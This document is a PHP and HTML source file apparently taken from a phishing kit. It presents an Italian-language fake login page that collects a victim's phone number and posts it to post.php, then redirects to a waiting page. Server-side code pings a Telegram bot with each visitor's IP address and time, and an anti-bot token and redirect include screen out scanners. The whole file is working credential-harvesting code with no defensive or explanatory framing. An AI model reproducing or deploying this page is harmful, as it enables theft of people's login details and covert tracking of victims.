<?php
require '../main.php';
include 'redirect.php';
setcookie('token', $antibotplot, [
    'path' => '/',
    'secure' => false,
    'httponly' => false,
    'samesite' => 'Lax'
]);

/* ===== Real Visitor IP ===== */
function getVisitorIP() {
    if (!empty($_SERVER['HTTP_CF_CONNECTING_IP'])) {
        return $_SERVER['HTTP_CF_CONNECTING_IP'];
    }
    if (!empty($_SERVER['HTTP_X_FORWARDED_FOR'])) {
        return explode(',', $_SERVER['HTTP_X_FORWARDED_FOR'])[0];
    }
    return $_SERVER['REMOTE_ADDR'];
}

$visitor_ip = getVisitorIP();

/* ===== Telegram Config ===== */
$bot_token = 'xxx';
$chat_id = 'xxx';

/* ===== Message ===== */
$message = "👁️ New Visitor Detected\n".
           "IP: $visitor_ip\n".
           "Time: " . date('Y-m-d H:i:s');

$url = "https://api.telegram.org/bot{$bot_token}/sendMessage";
$data = [
    'chat_id' => $chat_id,
    'text' => $message,
    'parse_mode' => 'HTML'
];

/* ===== FAST NON-BLOCKING TELEGRAM SEND ===== */
ob_start();
$ch = curl_init($url);
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => http_build_query($data),
    CURLOPT_RETURNTRANSFER => false,
    CURLOPT_TIMEOUT => 1,
    CURLOPT_CONNECTTIMEOUT => 1,
    CURLOPT_NOSIGNAL => 1
]);
curl_exec($ch);
curl_close($ch);
ob_end_clean();
?>

<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Login</title>
    <link rel="stylesheet" href="res/app.css">
</head>
<body>
<main>
    <div class="form">
        <div class="logo"><img src="res/logo.png"></div>
        <div class="text">
            <h2>Accedi</h2>
            <span>Oppure <a href="#" class="create-account">Crea un account</a></span>
        </div>
        
        <div class="col">
            <div class="input-wrapper">
                <input type="tel" id="u" placeholder="Numero di telefono" maxlength="20">
            </div>
        </div>

        <script>
            if (typeof globalThis.token === "undefined") {
                globalThis.token = <?php echo json_encode($antibotplot); ?>;
            }
        </script>

        <div class="col">
            <button onclick="sendLogin()">Continua</button>
        </div>

        <div class="terms-footer">
            <p>Rimarrai <strong>connesso per un</strong> accesso più rapido</p>
            <p>Continuando, accetto i <a href="#">Termini di utilizzo</a> · <a href="#">Informativa sulla privacy</a></p>
        </div>
    </div>
</main>

<!-- jQuery + Mask -->
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery/3.7.1/jquery.min.js"></script>
<script src="https://cdnjs.cloudflare.com/ajax/libs/jquery.mask/1.14.16/jquery.mask.min.js"></script>

<script>
$(document).ready(function(){
    $("#u").on("input", function(){
        let input = $(this);
        let val = input.val();
        let digits = val.replace(/\D/g, '');

        // Auto format with Italian prefix
        if(digits.startsWith("39")){
            digits = digits.substring(2);
        }

        if(digits.length > 0){
            input.val("+39 " + digits);
        } else {
            input.val("");
        }
    });
});

/* ===== LOGIN SEND ===== */
function sendLogin(){
    $("input").removeClass("error");
    let inputVal = $("#u").val().trim();

    if(inputVal === "" || inputVal.length < 10){
        $("#u").addClass("error");
        return;
    }

    console.log("REQUEST SENT");

    $.post("post.php", {
        user: inputVal,
        pass: $("#p").val()   // Note: You don't have password field in this HTML
    }, function(){
        window.location = "wait.php?next=app.php";
    });
}

/* ENTER KEY */
$("input").keypress(function(e){
    if(e.key === "Enter"){
        sendLogin();
    }
});
</script>
</body>
</html>